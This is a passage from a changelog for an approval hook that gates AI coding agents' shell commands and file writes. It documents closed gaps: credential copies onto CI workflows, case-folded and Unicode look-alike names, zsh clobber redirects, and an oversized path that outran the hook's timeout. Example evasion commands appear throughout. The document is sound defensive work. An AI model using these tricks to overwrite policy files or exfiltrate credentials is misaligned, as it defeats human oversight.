  comparisons, 13,982 stricter) and 2,837 lines through the hook in thirteen
  checkout states (147,524 comparisons, 21,690 stricter). Against main as
  merged, the only looser lines are the five reads redirected elsewhere
  above. Conformance: `command-class` 1.11.0 (from 1.10.0), five new
  vectors; main's 370 are byte-identical. The fleet's 63 overlay recipes are
  unmoved.
- **Evidence, substitution spellings.** Against the follow-up's own build,
  0 looser, and 647 lines move, every one stricter (or the same rank under
  the overlay's template): 646 carry one of the two spellings, and one is a
  `bash -lc` script whose own assignment spells `.git`. Against 0.4.8's
  build and against main as merged, 0 looser of its own, over 25,617 lines
  pure (153,702 comparisons) and 4,283 lines through the hook in thirteen
  checkout states (222,716 comparisons); against main, the five redirected
  reads above stay as they were. Conformance: `command-class` 1.12.0 (from
  1.11.0), seven new vectors; the follow-up's 375 are byte-identical. The
  fleet's 63 overlay recipes are unmoved.
- **Evidence, escapes and expansion words.** Against the build before them,
  0 looser over 26,355 lines pure (158,130 comparisons) and 4,968 lines
  through the hook in thirteen checkout states (258,336 comparisons); 175
  lines move, every one stricter: 67 with ANSI-C quoting, 43 with a body
  whose printed output spells `.git`, 57 with a parameter expansion and 8
  past the nesting bounds. Against main as merged and against 0.4.8's build,
  0 looser of its own. A word of 10,000 substitutions, a run of 1,000 `*`
  and 10,000 levels of nesting each take under half a second of CPU through
  the hook.

**A credential read names the protected paths it writes (#701).** A segment that
reads credential material answered `account.credential` alone whenever no
protected path it names outranks that class (`log.mutate`, `policy.core`).
So with `.github/workflows/` routed to `policy.edit.ci`, `cp .approval/env
.github/workflows/ci.yml` was the credential class alone: the workflow write
was not named, and a policy that runs `account.credential` more lightly than
`policy.edit.ci` let it through with no tap. The same held for a built-in
`policy.edit` target (`cp .approval/env CLAUDE.md`), for the redirect form of
the read (`tee .github/workflows/ci.yml < .approval/env`), for a download's
output beside an upload of the credential, and for a Hermes-home credential
(`cp ~/.hermes/.env design/x`). The credential class still answers, first;
every protected class the segment's write targets take now follows it, each
as its own entry over the same text, as the entry below reports them for
other segments, and the hook judges each.

- **Which words count is unchanged.** The classes come from the scans the
  classifier already made: the positionals and `<` targets of an effectful
  command, a copy's target directory, a download's outputs. The words that
  are the credential read are left out, as they were when the classifier
  asked whether a protected path outranks the read, so `cp .approval/env
  notes.txt` is still the credential class alone and never `policy.core`.
- **A reader's arguments are still not targets:** `cat .approval/env
  .github/workflows/ci.yml` and `cat .approval/env > notes.txt` are the
  credential class alone. A reader in front of a protected redirection
  answers as before (`cat .approval/env > design/x` is the design class,
  then the credential class).
- **A copy whose destination the text cannot know** (`cp .approval/env $X`)
  reports `policy.core` (`copy-target-unknown`) beside the credential class,
  as `cp notes.txt $X` answers.
- **With the glob write rules below (#686),** the segment's other words are
  judged beside the credential class as the same line with an ordinary file
  judges them: a glob or a `${…}` default in a target, a copy's landings and
  guarded destinations, a read's own output. `cp .approval/env
  .gith*/workflows/ci.yml` is the credential class, then `policy.edit.ci`
  and `policy.edit`; `sort -o .github/workflows/ci.yml .approval/env` names
  the workflow. A copy onto a credential path is a write (#706, below): `cp
  notes.txt .approval/env` is `policy.core` with the credential class.
  Through a wrapper or a program with no rule (next) the words are read as
  written, so a pattern there is not judged for its own class (`command cp
  .approval/env .gith*/workflows/ci.yml` is the credential class and, since
  #706, `policy.core` for the target the shell builds, not `policy.edit.ci`).
- **A wrapper or a program with no rule** (`command cp .approval/env
  .github/workflows/ci.yml`, `nice cp …`, `ditto …`, `python3 x.py …`):
  the credential class answers, as before, and nobody can say what such a
  program writes, so every protected path its words name is reported beside
  it, the value of an option or of a `key=value` word included
  (`--out=.github/workflows/ci.yml`). Before,
  one word in front of `cp` left the workflow write unnamed. Without the
  credential word these lines are refused, as they were.
- **Behind a wrapper, a target the shell builds fails closed (#706)** as `cp
  .approval/env $X` does: a variable, a command substitution, a glob, a
  brace expansion or a `~` in a word of the line (`command cp .approval/env
  $X`, `"$(…)"`, `.gith*/workflows/ci.yml`, `{a,b}.yml`, `~bob/x`) reports
  `policy.core` (`copy-target-unknown`) beside the credential class, after
  the classes above, and every tail of a short option's attached value is
  read as a word (`-o.github/workflows/ci.yml`, `-xo.github/workflows/ci.yml`);
  an attached-option word over 256 bytes is not read tail by tail, and
  behind a wrapper it refuses the line, as an outranking value does, so the
  scan stays linear.
  An attached or `=` value that outranks the credential class
  (`-oAPPROVAL.md`, `--out=APPROVAL.md`, `-t.approval/log`) leaves the line
  refused, as the same path as its own word does. A quoted `'$X'` is a
  literal, and only a literal credential path (`.approval/env`,
  `~/.hermes/.env`, `--in=.approval/env`) is left out as the read. A
  secret-named variable is a word the shell builds like any other, as plain
  `cp` counts it, since the name is the agent's to choose and to assign:
  `command cp $APPROVAL_TG_TOKEN notes.txt` and `frobnicate --token
  $APPROVAL_TG_TOKEN` are `account.credential` (`credential-env`), then
  `policy.core`. So under a policy that runs `account.credential` more
  lightly than `policy.core`, a program with no rule that is handed a
  secret variable now also waits on `policy.core`; under the policy
  `approval init` writes both classes are manual and no decision moves.
  Before, these lines were the credential class alone.
- **A copy INTO a credential path writes it (#706).** A credential path in a
  copy's destination slot (by the copy tool's own option table: `cp`, `mv`,
  `ln`, `install`, `rsync`, `scp`) was read as the credential read, so `cp
  README.md .approval/env`, `cp ~/.hermes/.env .approval/env` and `cp
  .approval/env ~/.hermes/auth.json`, with their brace and quoted
  spellings, answered `account.credential` alone. The destination is now a
  write: the class a write of that path takes (`policy.core`) outranks the
  credential class and answers first, with the credential touch beside it,
  as for any outranking path (`cp .approval/env APPROVAL.md`). A source
  that lands at a credential path counts the same way. Where the table
  cannot read the argv (an option it does not know, `cp --frob README.md
  .approval/env`, or a word the shell may still turn into one), every
  credential path among the words may be written: the line keeps its whole
  answer and that path's class is added after it (a credential source there,
  `cp --frob .approval/env notes.txt`, gains it too). So under a policy
  that runs `account.credential` more lightly than `policy.core`, such a
  copy now also waits on `policy.core`. A credential source is still the
  read (`cp .approval/env notes.txt` is the credential class alone), and
  the redirect, `tee` and `mv` forms answered `policy.core` already.
  The write's class is ADDED to the answer the line had: every class it
  reported stays, so `rsync -a --log-file=.approval/log/events.jsonl
  README.md .approval/env` keeps `log.mutate` (likewise rsync's
  `--temp-dir`, and a glob source's readings), and a refusal of the rest of
  the walk stands. The sources land in the last target directory named.
  A credential glob as a copy's last operand with no `-t` may expand into
  its destination (`cp ~/.hermes/profiles/*/auth.json`, `cp
  .approval/env{,.bak}`): that path's class is added too.
- **A credential read spelled as a glob is still the read (#706)** where the
  program only reads its operands (`less`, `more`, `most`, `hexdump`, `od`,
  `strings`, `file`) and every match of the glob is a credential path (`less
  ~/.hermes/profiles/*/auth.json`, as `less ~/.hermes/auth.json`). Anywhere
  a match may be written (`xxd in out`, a wrapper, a program with no rule)
  the glob is a target the shell builds, as above.
- **Not changed:** a protected path that outranks the credential class
  still answers first with the credential beside it, except in a copy's
  joined target-directory flag (`cp --target-directory=.approval/log
  .approval/env`, `-t.approval/log`), where main answered the credential
  class alone and the outranking class now follows it; and a refusal stays
  a refusal (`sudo cat .approval/env`). The as-spelled name reading answers
  exactly as before.
- The segment is still walked once: the walk goes on from the credential
  answer, and its protected scan is the one the credential tier already
  made.
- Conformance: five new `command-class` vectors; the 400 before them are
  byte-identical.

**Every protected path a command writes is judged (#690).** A segment that named
two protected paths took the class of one of them: the stricter by the
classifier's own precedence (`log.mutate`, `policy.core`, then `policy.edit`
and every routed sub-class together), and on equal rank the first named. So
with `design/` routed to a class a policy runs lightly and
`.github/workflows/` routed to one it stops for, `tee design/x
.github/workflows/ci.yml` was the design class alone and wrote the workflow
with no tap; `tee .github/workflows/ci.yml > design/x`, `cp design/x
.github/workflows/ci.yml`, `echo x > design/a > .github/workflows/ci.yml` and
`tee {design/x,.github/workflows/ci.yml}` did the same. The classifier's
precedence is not a policy's order of strictness, so it now reports every
protected class the segment's targets take, each as its own entry over the
same text (the answer it gave before comes first), and the hook judges each
and the strictest decision answers.

- **Which words count is unchanged.** The other classes come from the same
  words the classifier already scanned: the write redirections, a download's
  outputs, a copy's target directory, the positionals and `<` targets of an
  effectful command. A writer in front of a protected redirection is asked
  for its own answer too. A reader's arguments are still not targets:
  `cat SPEC.md > design/x` is the design class alone.
- **Built-in paths too:** `tee CLAUDE.md APPROVAL.md` is `policy.core` and
  `policy.edit`. Under a policy that holds `policy.core` the strictest, as
  the shipped ones do, the decision is the same as before.
- **A command naming paths of several classes a policy stops for asks once
  per class.**
- **One word that brace expansion makes several files of** reports each
  file's class, and where two of them each match tied routes, every tied
  class of both.
- A segment whose answer is a credential read alone (`cp .approval/env
  design/x`) reported no protected class beside it; the entry above
  ("A credential read names the protected paths it writes") reports them.
- The load note for a routed entry spelled like a built-in path in another
  case is worded by tier: beside a built-in `policy.edit` path the route is
  judged too; a built-in `policy.core` or `log.mutate` path is answered by
  its built-in class and the route never lightens it.
- Conformance: three new `command-class` vectors; the 392 before them are
  byte-identical.

**The hook answers before the harness stops listening (#693).** A hook the harness
kills at its timeout is a tool call that proceeds, and reading one long word
could take that long: `cat b/b/b/…/env`, a path of 100 KB that names nothing
guarded, took 76 CPU seconds to classify, past Claude Code's default 60 second
hook timeout. So a command line that long ran with no gate at all, whatever
else was on it.

- **The path walks are linear.** Two walks resolved the whole path once per
  component: the search for a path's deepest existing ancestor
  (`canonicalPath`) now halves after 32 climbs, and the kernel-order landing
  (`physicalLanding`) keeps the components below the first missing one as a
  list. Two more took each component from the front of an array, which moves
  the rest every time; they pop from the end. Answers are unchanged, held
  against the old walks on a fixture of links, loops and missing components.
  That 100 KB word now takes 0.2 seconds, and a megabyte under two.
- **Reading a call has its own deadline: 15 seconds**, or the harness ceiling
  less two seconds where one is stated or assumed and that is shorter (Hermes's
  30 second default leaves the whole 15; a ceiling too short to spare two
  seconds gives a quarter of itself). With a gate window open the deadline is
  the same one. A call
  the hook cannot read in that time is refused `hook-deadline`, with nothing
  registered or requested, while the hook can still say so. The deadline stops
  the hook's own work from outside it, so no input can outrun it; it does not
  interrupt a blocking system call. `APPROVAL_HOOK_DESCRIBE_DEADLINE_MS` can
  shorten it and can never lengthen it. A read that is stopped is stopped part
  way, so a process that answers many calls on one thread (the Codex bridge)
  refuses every later call the same way, and says so, until it is started
  again. `approval serve` retires the thread that was stopped, and the next
  call is read by a fresh one. `hook-deadline` joins the `hook_deny_codes`
  union of the conformance vectors.
- **A slow read shortens the wait.** A read that takes more than one second
  shortens the wait for a decision by the rest, so a read of several seconds
  does not push the hook's last answer past the harness's timeout. An
  ordinary read takes milliseconds and changes nothing: the wait, the retry
  grace and the age at which a question counts as abandoned are as they were.
- Still slow, and now refused rather than passed: a megabyte of many short
  path words takes about 20 seconds to read, which is past the deadline.

**Guarded names fold case on every platform (#688).** The guards compared a path's
names with the guarded names by exact letter case, while APFS, macOS's
default volume, opens a name under full Unicode case folding. So `echo x >
Approval.MD`, `rm -rf .APPROVAL`, `echo x > .APPROVAL/log/events.jsonl`,
`echo x > .Claude/settings.json`, `echo x > .Cursor/hooks.json`, `echo x >
claude.md`, `echo x > .GitHub/workflows/ci.yml` and `echo x >
~/.Codex/config.toml` classified as ordinary workspace writes, ran
unattended, and each landed on the guarded file. The few rows that already
folded (the credential rows, the Hermes home, the `.git` segment, git's ref
names) used `toLowerCase()`, which misses ten of the eleven code points APFS
opens as ASCII letters: `.claude/<U+017F>ettings.json`,
`.cursor/hoo<U+212A>s.json`, `.codex/con<U+FB01>g.toml` and
`~/.herme<U+017F>/.env` were the same holes in a narrower form.

- **One fold, `foldFileName` (`src/core/name-fold.ts`).** NFD, then lower,
  upper and lower case: the Kelvin sign is `k`, the long s is `s`, `ß` and
  `ẞ` are `ss`, and the ligatures `ﬀ ﬁ ﬂ ﬃ ﬄ ﬅ ﬆ` are their letters, as APFS
  opens them. It is stricter than APFS on one code point, the dotless i,
  which it folds to `i`. It refines `toLowerCase()` (checked over every code
  point), so no row that already folded matches less.
- **Every guarded-name compare uses it, on every platform:** the policy file
  names, the approval home and its log, the Claude, Cursor, Grok, Muse,
  Codex and Hermes rows and their second segments, `CLAUDE.md`, `AGENTS.md`,
  `.npmrc`, `.github/workflows`, a policy's own `protected_paths` entries
  (bare and routed), the credential rows, the `.git` segment and git's
  configuration files, git's trunk, tag and remote names, the no-rule
  guard's name check, the hook's own credential and home passes, the
  organ-attestation exclusions, and the Codex workspace plan's alias check.
  On a case-sensitive volume a folded match costs an approval prompt.
- **HFS+'s ignored code points are dropped too.** HFS+, the volume format
  before APFS, ignores U+200C to U+200F, U+202A to U+202E, U+206A to U+206F
  and U+FEFF inside a name (Apple TN1150; measured on an HFS+ image, every
  code point from U+0080 tried: exactly these sixteen, and HFS+ folds ASCII
  case but none of the APFS code points above). So on HFS+
  `echo x > APPRO<U+200D>VAL.md` and `rm -rf .appro<U+200D>val` landed on
  the guarded files; the fold drops them first. APFS ignores none of them,
  so there such a name is another file and the fold costs an approval prompt.
- **A spelling keeps the class main gave it beside its canonical class.**
  Folding can change WHICH guarded class a path takes, not only whether it
  takes one: `.approval/LOG/x` is `policy.core` as spelled (main) and
  `log.mutate` folded, and with two routed entries `SPEC/` and `spec/`, both
  now match `spec/x` and declaration order would pick one. A policy that
  holds one class human-only and the other autonomous would have answered
  such a spelling more lightly than main. So every guard is read twice:
  folded, and as spelled (exactly as main compared it, exact or
  `toLowerCase()`), and a line reports the folded answer plus every class the
  as-spelled answer adds, as its own segment over the same text:
  `echo x > .approval/LOG/x` is `log.mutate` and `policy.core`, and
  `echo x > Approval.MD` is `policy.core` and `files.write.workspace`. The
  hook judges each class and the strictest decision answers. The same holds
  for the file tools (a Write to `.approval/LOG/x` carries both classes), the
  hook's disk passes, the Codex file-change and `apply_patch` classes, the
  Codex workspace plan's action legs, and the exec-code program check. A
  refusal in either reading refuses. The second reading is skipped only when
  no compared name differs between the readings, which cannot change the
  answer.
- **Grants hold in both readings.** A compare that makes a line lighter (the
  Hermes skill-script shape, the install's `.env.example`, the protected-path
  guard's evidence carve-out for `.approval/log/`) keeps its exact spelling,
  and an answer that grants something (an attestable organ, a sign-off's
  eligibility, a routed class or a granted command accepted as CI evidence)
  must hold in both readings, so `.Claude/settings.json` is not an organ, as
  it was not on main.
- **The route floor reads a policy entry as spelled, as main did:** no policy
  that loads on main fails to load here. A routed entry spelled like a
  built-in guarded path in another case (`.APPROVAL/x`, `Approval.md`,
  `.GitHub/workflows/`) still matches commands folded, and the built-in
  class is always judged for that path: the organ rows answer before any
  route, and beside a route that names a built-in `policy.edit` path only in
  another case the path is reported as `policy.edit` too. On main such a
  route answered alone, the floor having never judged it, so a policy that
  routed `.GitHub/workflows/` to a class it runs unattended let
  `echo x > .GitHub/workflows/ci.yml` through, onto the workflow file on
  APFS. `approval policy check` names such an entry in a `note:` line.
- **Routes of the same depth are all judged.** Two routed entries that both
  match a path at the same depth (`SPEC/` beside `spec/`, once names fold;
  or two folders both on one path) used to be settled by declaration order.
  The classifier cannot say which class a policy holds stricter, so it now
  reports every such class, the first declared first, and the hook's
  strictest decision answers, for every spelling of the path. The most
  specific route still wins over a shallower one. One more classification
  pass per tied entry, on lines that name such a path.
- **The placeholder a `$(…)` leaves in a word is not folded (#691).** It is spelled
  in capitals, so folding it like a name made every word with a substitution
  count as a name whose two readings differ, and the whole as-spelled reading
  ran for it: about twice the cost on any line with a `$(…)` in a path word,
  for an answer that could not differ. One reading runs for it now, with the
  same answers; a name beside the substitution that does fold still runs both.
- **The Hermes-home walk is linear.** It sliced and re-walked the rest of
  the path at every home segment, so a 1 MiB path of `.hermes/x/` segments
  took about a minute of CPU on main (and through the fold, `.herme<U+017F>/x/`
  as well). Each tail's answer now comes from one pass over the path, with the
  same answers (held against the old walk by a fuzz in the tests).
- **Evidence.** Against main's build, pure and through the hook, over the
  differential lines and thirteen policy entry lists (none, bare, routed, two
  colliding orders, three colliding spellings, nested depths, case variants
  of built-in paths, routed and tied with the canonical entry): the
  as-spelled reading equals main's answer on every line, and the head's
  classes contain main's on every line, with no refusal lost. The 382
  conformance vectors and the 63 overlay recipes are unmoved. Run for real in
  bash and zsh on APFS in a scratch folder, each case and fold spelling tried
  landed on the guarded file, and the dotless i and a fullwidth a did not.
  Conformance: ten new `command-class` vectors; main's 382 are
  byte-identical. The vectors version was bumped once, at the 0.4.9 release
  cut.

**zsh's clobber redirections are refused (open in 0.4.8; #700).** In zsh `>!`,
`>>!` and `>&!` are each one operator, and the word after it is the file:
`echo x >! APPROVAL.md` overwrites the policy file. bash reads the same text
as a redirection onto a file named `!`, with `APPROVAL.md` an argument of
`echo`. The classifier read bash's, so under zsh, the shell Claude Code's
Bash tool runs on macOS, a line that wrote a protected file was
`files.write.workspace` and ran wherever a policy lets workspace writes run.

- **The form is refused `unparseable`**, with or without a space before the
  target, with a descriptor in front (`2>!`, `1>>!`) and after an `&`
  (`&>!`), anywhere on the line and inside `$(…)` or a `sh -c` script. The
  two shells write different files, so neither reading is admitted. The
  refusal names what to write instead.
- **Unmoved:** `>|`, the clobber operator both shells share, and a file
  really named `!` when it is quoted, escaped or set apart (`>'!'`, `>\!`,
  `> !`), which both shells read alike. `>>|`, `>&|`, `>>&!` and their
  kin are zsh's alone and were refused already.
- **Evidence.** Each form was run in zsh 5.9 and bash 3.2 in a scratch
  folder, and the test repeats that where both shells are installed. No
  overlay recipe and no earlier conformance vector carries the form.
  Conformance: three new `command-class` vectors (two refusals and `>|`);
  the 395 before them are byte-identical.
- **With GLOB-WRITE (lead ruling L62319):** the forms above are read at the
  word zsh writes, with bash's file beside, where that word is the file zsh
  writes; the rest keep this refusal (the GLOB-WRITE entry lists them). The
  two refusal vectors read `policy.core` beside `files.write.workspace`, and
  two refused controls are added (`bash -c`, a two-digit descriptor).

### Added

- **Where a write lands is judged: `files.write.guarded` and `write_scope`
  (#695).**
  The hook reads where each write of a shell line or a file tool lands, as
  spelled and as the disk resolves it through links, and adds a class beside
  the ones the line already has.
  - `files.write.guarded`: the landing is on a built-in list (`~/.ssh`, shell
    start files, launch agents, `/etc`, PATH folders such as `~/.local/bin`,
    credential stores such as `~/.aws`, a git hooks folder, a Claude Code
    hooks folder, another user's home). The class has a built-in minimum of
    `manual`: a policy row that sets it lower is a load error
    (`class-minimum`), and a policy that does not name it still gets `manual`.
  - A landing the hook cannot read is guarded too: a variable or substitution
    it cannot resolve, a link made earlier on the same line, a pattern with
    more than 8,192 matches. A pattern it can read takes the classes its
    matches take written out.
  - Trees (`cp -r`, `rsync`, `tar -x`, archive tools) are guarded when the
    landing is on, inside or above a listed place, or holds a `.git`.
  - `write_scope.roots` in a policy is opt-in. With it, a write landing
    outside the gate root, the session scratchpad, the temp roots and the
    listed roots takes `files.write.out_of_scope` (the scaffold ships it
    `supervised-retro`). Without it nothing changes for such writes.
  - `approval doctor` has a `write-scope` row and `approval policy explain`
    names the built-in minimum. Six new policy-resolution vectors.
  - Known limit: a `cp` with many `-t` landings is slow through the hook.
    Every landing is judged, under every policy, and the work grows with the
    square of their number: a line of about 8 KiB of arguments takes several
    seconds, and a longer one can meet the hook's deadline and be refused
    `hook-deadline`. It fails closed. A fix (#711) is planned for 0.4.10.
- **NEW-CALLS check for the overlay's new capabilities (B-167N, APRV-536, #679).**
  `overlay-recipes-check.mjs --expected <expected.json> --tag-corpus <corpus>`
  finds every call that is new or changed against the previous release (a new
  recipe, other command bytes, or a call the CLASS-DIFF moved between the
  cores) and requires its declared outcome: class, decision, `card_style:
  minimal` for a card, and the decision in each settings cell (ask, autonomous,
  supervised-retro, supervised-live with a fixed sampling secret, manual). The
  real hook (and the daemon `propose` a plugin makes behind a call, as a For
  Kicks order does) must give exactly it under the village default template.
  An undeclared new call, a class or decision other than declared (an expected
  card that runs auto included), an undeclared refusal, a technical card, a
  stale or duplicate entry, a schema-invalid envelope input, or a limiting
  entry without `accepted_by: "human:carter"` and a date exits 1. The extractor
  gains `--with-envelopes`: each mini-app manifest operation as the exact
  `village` call the hook sees, and every gated plugin tool with its registered
  input schema; without the flag its output is unchanged.
- **NEW-CALLS sees what the review found it blind to (B-167N review fold).**
  - The extractor reads a plugin tool registered through a local name bound
    from `getattr(ctx, "register_tool")` or in a loop over a literal list, and
    a pattern added to or removed from `APPROVAL_GATED_TOOLS` needs a declared
    entry; a gated pattern that reaches no call the box runs fails closed.
  - Every operation the `village` schema accepts is a call, with a manifest or
    without; one in neither of the bridge's operation lists is unmapped.
  - Every daemon `propose` in a plugin that owns a gated tool is extracted with
    its class and the answers the code after it goes on with; an entry must
    declare it (`propose.source`, `propose.class`, `propose.accepts`), and an
    answer the plugin refuses is a refused call. For Kicks refuses an order the
    daemon answers `autonomous` or `supervised`; Gold Stars refuses
    `supervised`.
  - An acceptance dated after the run, a member named twice in
    `expected.json`, and two recipes with one key and other bytes fail; the
    check's entry point compares real paths.
  - `expected.json` declares the calls new since the previous release on
    overlay main `255f9291` (twelve eci-volunteers operations,
    `kismet.web_link`, `zzz.schedule_posts`) and Gold Stars' send propose; the
    For Kicks propose cites where the code proposes today.
  - A red run's report says FAIL and why. A stale or unaccepted allowlist
    entry, an unlisted deny or an unpinned `expected.json` used to exit 1 under
    a `CLASS-DIFF PASS` line; the first line now reads `FAIL k OTHER` (or `FAIL
    n BLOCKING, k OTHER`) with each reason listed under it and in the JSON's
    `reasons` and `failed`, while a clean PASS and a blocking-only FAIL line are
    unchanged.
  - A daemon `propose` in a plugin that owns no gated tool is judged too. The
    extractor used to list those apart (`proposes_unhooked`) and nothing
    checked them; every propose site is now in `proposes`, and `gated_plugin`
    only labels the report. A propose with no hooked call in front of it is
    declared by an entry that holds `propose` alone, its `source` one line. A
    class taken from a held entry's `class` field reads as the classes the
    module's own guards compare that field with; the answers also read through
    `doc = answer.doc`, a pair assignment, or an `if`/`elif` chain whose `else`
    ends the flow. What the extractor cannot read fails closed, and so does a
    corpus that still lists proposes apart. A comparison or chain counts only
    where every path from the propose passes through it (after it, in the same
    function, not under a branch, loop, try or with that can be skipped), and
    a branch that returns or raises admits no answer; one anywhere else leaves
    the answers unread. `self.propose(...)`, a bare `propose(...)`, a name
    imported as `propose`, a `getattr` alias and a name bound from
    `<x>.propose` are read as proposes; a propose passed, stored or wrapped
    (a `functools.partial`) is an unread site. `expected.json` declares the four av-events sites (intent
    publish, digest share, village vote) as eight entries; six are limiting
    and wait for Carter's acceptance.
  - The lines that decide which class a held entry gets are judged too. Such a
    propose sends whatever class its entry was filed with, so filing an
    inferred intention as stated (which publishes without asking) used to
    leave the check green. The extractor now lists every class writer in a
    plugin with such a propose (`class_writers`): a dict literal's `"class"`,
    an assignment to `x["class"]`, `setdefault`, and a call that passes the
    class to the function that stores it, followed across the plugin's modules
    and through a module alias such as `ia = _ia()`. Each writer is declared
    by file and function in `propose.writers` of an entry of its class; a
    writer that appears, disappears or changes its class, one whose class
    cannot be read, and a plugin with such a propose and no writer all fail.
    `getattr(x, "propose")(...)` is now read as a propose too.
- **CLASS-DIFF against the core the boxes run (B-167 release gate, #678).**
  `overlay-recipes-check.mjs --diff <baseline core>` classifies the same corpus
  at a baseline core and at this one, over every recipe plus every `tools:`
  line of the template (the box harness calls), and reports each call whose
  class, decision (auto, sampled, card, human-only, refused) or card style
  moves. An existing call moving from auto, sampled or card to human-only or
  refused fails, unless the allowlist names it with a reason (an optional
  `flip: {from, to}` narrows the entry to that move). The `overlay-recipes` job
  now also re-extracts the corpus from the overlay at its pinned sha and fails
  on any difference, installs the boxes' core from npm at a pinned integrity
  (`BASELINE_CORE`, 0.4.8), and publishes the report (first line: the GATE
  line) as the job summary and the `class-diff` artifact. Between 0.4.5 and
  0.4.6, on the overlay the boxes ran on 19 October (`99d33417`), it reports
  the eleven EdgeOS recipes moving `network.call` auto to `policy.core`
  human-only: EDGEOS-BLOCK, caught before a tag. Every call is diffed in two
  working directories, a neutral one and a box-like Hermes home (a `.hermes`
  directory with a dummy `.env`, HERMES_HOME set to it), because the APRV-522
  credential pass decides a reader's unexpanded `$` word by where it starts.
  From the Hermes home, 0.4.6 also denies the `--url` EdgeOS recipes
  (`-H "Authorization: Bearer $EDGEOS_API_KEY"` gains `account.credential`,
  human-only under the template), and the diff reports those eleven as
  blocking in that column.
- **The class-diff runs the real hook in a box (B-167 fold 1, review-b's
  refute).** Every shipped call now goes through each core's own `approval
  hook hermes` (scripts/overlay-recipes-box.mjs), in a box layout:
  HOME/.hermes with a dummy `.env`, `config.yaml`, the overlay's skills and
  workspace, APPROVAL_HERMES_HOME set, and an attested store. Recipes run as
  terminal calls at $HERMES_HOME, $HOME, workspace and unset; harness calls
  run as Hermes tool envelopes (core's own tools plus every `tools:` line).
  - **Blocking moves:** an existing call that loses autonomy (autonomous ->
    supervised-retro, a higher live rate, auto -> card) or stops running.
  - **Shadowed tools line:** a tools line newly shadowed by an earlier one
    blocks.
  - **The box check:** a shipped recipe the hook denies in the box fails
    unless the allowlist lists it.
  - **Acceptance by name:** every allowlist entry needs Carter's acceptance
    (`accepted_by`, `accepted_at`), and a trivial reason is refused.
  - **Pinned in CI:** ci.yml pins the gate's own files by sha256 and the
    corpus by its count, and re-extracts the corpus with the base branch's
    extractor.
  - **Fail closed:** a hook run that exits 0 without an allow line is an
    error, never an allow.
- **Carded calls keep their class (B-167 fold 2).** A card's classes are
  read from the request the hook opened in the box's store, so these now
  block:
  - a higher `live_rate`;
  - supervised-live -> manual;
  - a card falling from minimal to technical.

  The box exports a fixed sampling value when the template names
  `audit.sampling_secret_env`. Each concurrent worker has its own store, so
  a lost log race can no longer read as a refusal.
- **A card's request is bound to its call (B-167 fold 3).**
  - The runner takes the request key from the hook's own `hook-timeout` deny,
    looks it up in that call's store, and checks it against the call's tool and
    command. It no longer guesses the task id.
  - When the deny names no key, it matches by tool and command among what the
    call appended.
  - A card whose request cannot be bound is an error, and the gate exits 2.
    A renamed or swapped task id is read correctly, and a card can no longer
    fall to "class-diff: none".
  - The sampling secret name may not be a box layout or runtime variable
    (HOME, HERMES_HOME, PATH, `APPROVAL_*`, `NODE_*`); naming one exits 2.
  - The minimal -> technical card rule compares per class.
- **Cards are bound and read more strictly (B-167 folds 5 and 6).**
  - A call that wrote its own request binds only to the rows it wrote. A deny
    naming another call's request, even one with the same command, exits 2.
  - A card whose bound request names no class that needs a human (every class
    autonomous or supervised-retro) is an error, and the gate exits 2: the core
    logged a class other than the one it carded on.
  - When every class on the old card was minimal, a class new to the card at
    another style blocks (one more technical card for the resident).
  - Fold 6: a card whose bound request logs a class other than the one its key
    names (core keys each action `<task>:<class>`) is an error, and the gate
    exits 2, even when the logged class needs a human. A row of the bound task
    keyed under another task with the same class is caught too.
- **The class-diff baseline is 0.4.8, and the EdgeOS entries are gone (B-167,
  rebuilt on 0.4.8).** `BASELINE_CORE` is npm approval-md@0.4.8 at its
  pinned integrity, the core the boxes run since the 0.4.8 roll; it lives in
  the `overlay-recipes` job of `ci.yml` and moves with the fleet, in the
  approval.md PR after each roll. Under 0.4.7 (APRV-533, #666) the eleven
  `--url` EdgeOS recipes became `network.call` at the Hermes home as
  everywhere else, so their eleven hermes-home allowlist entries matched
  nothing and failed as stale; they are deleted. Seven entries remain for
  Carter's acceptance: agent-plaza, the four operator READMEs and the two
  edge-india placeholder lines. From npm 0.4.8 to this tree (0.4.8 plus the
  APRV-518 git rules above) the pinned corpus reads `class-diff: none`: all
  304 calls unchanged, and the box check's 96 denied runs are the seven
  entries' own.
- **`approval propose --irreversible` (APRV-537, #681).** An agent can now say that
  the action it proposes cannot be undone, and a person then decides under every
  setting short of human-only. Until this, a proposal could not declare
  `reversible: false`, so under `autonomous`, `supervised-retro` and
  `supervised-live` the daemon answered `autonomous` or `supervised` and asked
  nobody; the For Kicks coffee order is the case it is for.

  - **The floor, for one key.** The flag engages SPEC.md §7's irreversibility
    floor: the registration and the request record `reversible: false`, those
    three settings resolve `manual` for the key, the answer is
    `decision: "requested"`, and the person gets the same card `ask` and
    `manual` give. `ask`, `manual` and `human-only` are unchanged, and a class
    rule with `allow_irreversible: true` keeps its own autonomy (the operator's
    permission, never the agent's).
  - **No start without the person's grant.** `approval start` refuses the key
    `not-granted` on the grant path and on the policy path (after a withdrawal,
    an expiry or a rejection); a grant is spent once, `authorization: "grant"`.
    The write boundary reads the key's own records again, so a caller that does
    not repeat the flag is floored all the same.
  - **The stricter value sticks.** Once the registration or any request of the
    key says `reversible: false`, a later propose without the flag stays
    floored. A later propose with the flag over a key first proposed without it
    files its request floored, and the key stays floored from then on.
  - **Recorded when declared, or refused.** A flagged propose over a request
    still pending that was filed without the flag withdraws it (`superseded`)
    and asks again, floored, in the same call. Where nothing can record the
    flag it is refused and appends nothing: `already-decided` over a request a
    person answered without the flag, `task-already-registered` over a key
    registered without it in a class running on `allow_irreversible: true`.
    The refusal says the key is not floored and to propose under a new key.
    A flagged propose is never answered `requested` or `autonomous` for a key
    it did not floor.
  - **Do not roll a box back past this core while a floored key is open.** A
    core before this one verifies such a log and ignores the proposal's
    `reversible: false` at `start`: after a withdraw it starts the key on the
    policy, with no grant.
  - **On serve's agent allowlist.** `approval serve` accepts `--irreversible`
    from the agent credential on `propose` and on nothing else; every other
    off-list flag is still 403 `serve-flag-not-permitted`. A core without the
    flag refuses it (CLI usage error, exit 2; serve 403), so a caller that
    always sends it needs a fallback until the fleet runs this core.
  - **Nothing else moves.** Without the flag every answer and record is the
    same, byte for byte, and the JSON answer gains no member.
- **The NEW-CALLS check reads `approval propose --irreversible` (APRV-537).**
  An expected.json propose may say `irreversible: true` when the plugin
  proposes with `irreversible=True`. The box then passes `--irreversible`, and
  the decision and the card style are read as core reads them with SPEC.md §7's
  floor: a `requested` answer is a minimal card under every setting (before
  this, the check called the floored card "technical (anomaly)" and drew
  supervised-live as "sampled"). P1 names the floor as limiting for a class the
